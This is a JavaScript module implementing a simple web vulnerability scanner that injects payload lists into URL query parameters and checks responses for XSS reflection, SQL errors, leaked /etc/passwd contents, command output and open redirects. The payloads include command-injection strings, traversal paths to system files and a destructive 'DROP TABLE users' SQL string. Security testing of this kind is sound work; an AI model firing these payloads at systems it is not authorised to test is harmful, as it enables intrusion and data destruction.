const axios = require('axios');

const XSS_PAYLOADS = [
    '<script>alert(1)</script>',
    '"><script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    'svg/onload=alert(1)>',
    'javascript:alert(1)',
    '"><img src=x onerror=alert(1)>',
    '<details open ontoggle=alert(1)>'
];

const SQLI_PAYLOADS = [
    "' OR '1'='1",
    "' OR 1=1 --",
    "admin' --",
    "'; DROP TABLE users; --",
    "\" OR 1=1 --",
    "' OR 'a'='a",
    "1' ORDER BY 1--",
    "1' UNION SELECT NULL--",
    "1 AND 1=1"
];

const TRAVERSAL_PAYLOADS = [
    '../../../../../../etc/passwd',
    '../../../../../../windows/win.ini',
    '/etc/passwd',
    'C:\\boot.ini',
    '..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\etc/passwd'
];

const CMD_PAYLOADS = [
    '; id',
    '| id',
    '`id`',
    '; whoami',
    '| whoami',
    '$(whoami)',
    '; dir',
    '| dir'
];

const REDIRECT_PAYLOADS = [
    'https://google.com',
    '//google.com',
    '/%09/google.com',
    'javascript:alert(1)'
];

async function scanLink(url, log) {
    const results = [];
    const urlObj = new URL(url);
    const params = urlObj.searchParams;

    if (params.toString() === '') {
        return [];
    }

    log(`Testing parameters for ${urlObj.pathname}`);

    for (const [key, value] of params) {
        // 1. Test XSS
        for (const payload of XSS_PAYLOADS) {
            try {
                const testUrl = new URL(url);
                testUrl.searchParams.set(key, payload);
                const response = await axios.get(testUrl.href, { timeout: 3000, validateStatus: false });
                
                if (typeof response.data === 'string' && response.data.includes(payload)) {
                    log(`[!] POSSIBLE XSS DETECTED on: ${key}`);
                    results.push({
                        type: 'XSS',
                        parameter: key,
                        payload: payload,
                        url: testUrl.href,
                        severity: 'High',
                        details: `Input reflected in response body without sanitization.`
                    });
                    break;
                }
            } catch (e) { /* ignore */ }
        }

        // 2. Test SQLi
        for (const payload of SQLI_PAYLOADS) {
            try {
                const testUrl = new URL(url);
                testUrl.searchParams.set(key, payload);
                const response = await axios.get(testUrl.href, { timeout: 3000, validateStatus: false });
                
                const dbErrors = [
                    "SQL syntax", "mysql_fetch", "ORA-01756", "SQLite3::query", 
                    "PostgreSQL query failed", "Dynamic SQL Generation", "Unclosed quotation mark"
                ];
                
                if (typeof response.data === 'string' && dbErrors.some(err => response.data.includes(err))) {
                    log(`[!] POSSIBLE SQLi DETECTED on: ${key}`);
                    results.push({
                        type: 'SQL Injection',
                        parameter: key,
                        payload: payload,
                        url: testUrl.href,
                        severity: 'Critical',
                        details: `Database error message detected in response.`
                    });
                    break;
                }
            } catch (e) { /* ignore */ }
        }

        // 3. Test Path Traversal
        for (const payload of TRAVERSAL_PAYLOADS) {
            try {
                const testUrl = new URL(url);
                testUrl.searchParams.set(key, payload);
                const response = await axios.get(testUrl.href, { timeout: 3000, validateStatus: false });
                
                const traversalSignatures = ["root:x:0:0:", "[boot loader]", "[fonts]", "daemon:x:1:1:"];
                if (typeof response.data === 'string' && traversalSignatures.some(sig => response.data.includes(sig))) {
                    log(`[!] PATH TRAVERSAL DETECTED on: ${key}`);
                    results.push({
                        type: 'Path Traversal',
                        parameter: key,
                        payload: payload,
                        url: testUrl.href,
                        severity: 'High',
                        details: `Sensitive file content (e.g., /etc/passwd) leaked via parameter.`
                    });
                    break;
                }
            } catch (e) { /* ignore */ }
        }

        // 4. Test Command Injection
        for (const payload of CMD_PAYLOADS) {
            try {
                const testUrl = new URL(url);
                testUrl.searchParams.set(key, payload);
                const response = await axios.get(testUrl.href, { timeout: 3000, validateStatus: false });
                
                const cmdSignatures = ["uid=", "groups=", "Volume Serial Number", "Directory of"];
                if (typeof response.data === 'string' && cmdSignatures.some(sig => response.data.includes(sig))) {
                    log(`[!] COMMAND INJECTION DETECTED on: ${key}`);
                    results.push({
                        type: 'OS Command Injection',
                        parameter: key,
                        payload: payload,
                        url: testUrl.href,
                        severity: 'Critical',
                        details: `Command output (e.g., id or dir) detected in response.`
                    });
                    break;
                }
            } catch (e) { /* ignore */ }
        }

        // 5. Test Open Redirect
        if (key.toLowerCase().includes('url') || key.toLowerCase().includes('redirect') || key.toLowerCase().includes('goto')) {
            for (const payload of REDIRECT_PAYLOADS) {
                try {
                    const testUrl = new URL(url);
                    testUrl.searchParams.set(key, payload);
                    const response = await axios.get(testUrl.href, { 
                        timeout: 3000, 
                        maxRedirects: 0, 
                        validateStatus: (status) => status >= 200 && status < 400 
                    });
                    
                    if (response.status >= 300 && response.status < 400 && response.headers['location'] && response.headers['location'].includes('google.com')) {
                        log(`[!] OPEN REDIRECT DETECTED on: ${key}`);
                        results.push({
                            type: 'Open Redirect',
                            parameter: key,
                            payload: payload,
                            url: testUrl.href,
                            severity: 'Medium',
                            details: `Application redirects to untrusted external URL.`
                        });
                        break;
                    }
                } catch (e) { /* ignore */ }
            }
        }
    }

    return results;
}

module.exports = { scanLink };


module.exports = { scanLink };
